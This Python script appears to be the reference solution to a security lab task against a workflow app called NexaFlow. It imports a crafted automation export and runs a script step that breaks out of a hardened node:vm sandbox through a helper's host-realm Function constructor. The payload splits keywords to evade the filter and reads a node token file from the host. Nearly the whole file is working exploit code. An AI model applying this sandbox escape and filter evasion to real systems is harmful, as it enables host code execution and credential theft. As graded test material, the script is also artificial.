#!/usr/bin/env python3
"""REST-VH-04 Automation import: a hardened sandbox and a host-realm helper. Reference solution.

    python3 solution.py --app http://127.0.0.1:8580

An automation is imported as an export file (JSON whose bundle is the automation, base64-encoded) and played
with a dry run. Script steps, which exports from older workspaces may contain, run in a hardened node:vm context:
no prototype, no code generation from strings, a keyword filter after NFKC, and helpers wrapped in a Proxy that
hides their constructor. The helpers are still functions of the host realm and the Proxy forwards
getPrototypeOf, so Object.getPrototypeOf(helpers.round) is the host's Function.prototype, whose constructor is
the host's Function. Python 3 standard library only. Exit status 0: the node token was returned; 1: a step was
blocked (the patched build stops at step 2).
"""
from __future__ import annotations

import argparse
import base64
import html
import http.cookiejar
import json
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

TOKEN_FILE = "/srv/worker/secrets/node-token"
# 'constructor', 'process' and 'require' are split so that the keyword filter never sees them.
READ_TOKEN = ("Object.getPrototypeOf(helpers.round)['con'+'structor']('return pro'+'cess')()"
              f".mainModule['re'+'quire']('fs').readFileSync('{TOKEN_FILE}','utf8')")


class Blocked(Exception):
    """A step did not work: the patched build stops the chain here."""


class Response:
    def __init__(self, status: int, headers, text: str):
        self.status, self.headers, self.text = status, headers, text

    def json(self):
        return json.loads(self.text) if self.text else None


class NexaFlow:
    """NexaFlow through the gateway: a signed-in browser session for pages, the account's API key for the API."""

    def __init__(self, app: str, user: str, password: str):
        self.app = app.rstrip("/")
        self.browser = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
        self.post_form("/login", {"username": user, "password": password})
        match = re.search(r"nfk_[0-9a-f]{32}", self.page("/account"))
        if not match:
            raise Blocked(f"could not sign in to NexaFlow as {user}")
        self.key = match.group(0)

    def page(self, path: str) -> str:
        with self.browser.open(self.app + path, timeout=60) as resp:
            return resp.read().decode()

    def post_form(self, path: str, fields: dict) -> tuple[int, str]:
        token = re.search(r'name="csrf_token" value="([^"]+)"', self.page(path)).group(1)
        data = urllib.parse.urlencode({**fields, "csrf_token": html.unescape(token)}).encode()
        try:
            with self.browser.open(self.app + path, data, timeout=60) as resp:
                return resp.status, resp.read().decode()
        except urllib.error.HTTPError as err:
            return err.code, err.read().decode()

    def api(self, method: str, path: str, body=None, headers: dict | None = None,
            content_type: str = "application/json") -> Response:
        hdrs = {"X-API-Key": self.key, **(headers or {})}
        data = None
        if body is not None:
            data = body.encode() if isinstance(body, str) else json.dumps(body).encode()
            hdrs["Content-Type"] = content_type
        req = urllib.request.Request(self.app + path, data=data, method=method, headers=hdrs)
        try:
            with urllib.request.urlopen(req, timeout=60) as resp:
                return Response(resp.status, resp.headers, resp.read().decode())
        except urllib.error.HTTPError as err:
            return Response(err.code, err.headers, err.read().decode())


def export_file(name: str, steps: list[dict]) -> dict:
    """An automation export as another workspace writes it: the automation is the base64 bundle."""
    automation = {"name": name, "event": "invoice.paid", "steps": steps}
    return {"format": "nexaflow.automation-export", "version": 2,
            "bundle": base64.b64encode(json.dumps(automation).encode()).decode()}


def import_and_run(nf: NexaFlow, name: str, steps: list[dict]) -> tuple[Response, Response | None]:
    imported = nf.api("POST", "/api/v2/automations/import", export_file(name, steps))
    if imported.status != 201:
        return imported, None
    return imported, nf.api("POST", f"/api/v2/automations/{imported.json()['id']}/dry-run", {})


def script(nf: NexaFlow, source: str):
    """Run one script step; returns (result, error)."""
    imported, run = import_and_run(nf, "VAT check", [{"type": "script", "source": source}])
    if run is None:
        return None, imported.json()["error"]["message"]
    if run.status != 200:
        return None, run.json()["error"]["message"]
    return run.json()["steps"][0]["result"], None


def solve(args) -> str:
    nf = NexaFlow(args.app, args.user, args.password)
    print(f"[0] signed in as {args.user}; API key {nf.key[:8]}…")

    # 1. An ordinary export file: declarative steps only.
    imported, run = import_and_run(nf, "Paid invoices", [{"type": "set", "field": "collection_status",
                                                          "value": "closed"}, {"type": "tag", "tag": "paid-in-full"}])
    if run is None or run.status != 200:
        raise Blocked(f"step 1: the import or dry run failed ({imported.status}: {imported.text[:200]})")
    print(f"[1] imported {imported.json()['id']}; dry run actions: {run.json()['actions']}")

    # 2. A script step, as exports from older workspaces have them.
    value, error = script(nf, "log('VAT for', data.invoice_number); helpers.round(data.amount * 0.2, 2)")
    if error:
        raise Blocked(f"step 2: script steps are refused ({error})")
    print(f"[2] script step result: {value}")

    # 3. What the hardening does.
    for probe in ("process.version", "this['con'+'structor']['con'+'structor']('return 1')()",
                  "[helpers['con'+'structor'], helpers.round['con'+'structor']]",
                  "Object.getPrototypeOf(helpers.round) === Object.getPrototypeOf(function () {})"):
        value, error = script(nf, probe)
        print(f"[3] {probe}\n      -> {error or json.dumps(value)}")

    # 4. The helper's prototype is the host realm's Function.prototype: its constructor compiles in the host.
    value, error = script(nf, READ_TOKEN)
    if error or not isinstance(value, str) or not re.fullmatch(r"[0-9a-f]{32}", value.strip()):
        raise Blocked(f"step 4: the file was not read ({error or value})")
    print(f"[4] script step result: {value.strip()}")
    return value.strip()


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--app", default="http://127.0.0.1:8580", help="NexaFlow base URL")
    parser.add_argument("--user", default="priya.raman")
    parser.add_argument("--password", default="NexaFlow!2026")
    args = parser.parse_args()
    try:
        token = solve(args)
    except Blocked as exc:
        print(f"BLOCKED at {exc}")
        return 1
    print(f"OBJECTIVE: node token of api-vh-automation: {token}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
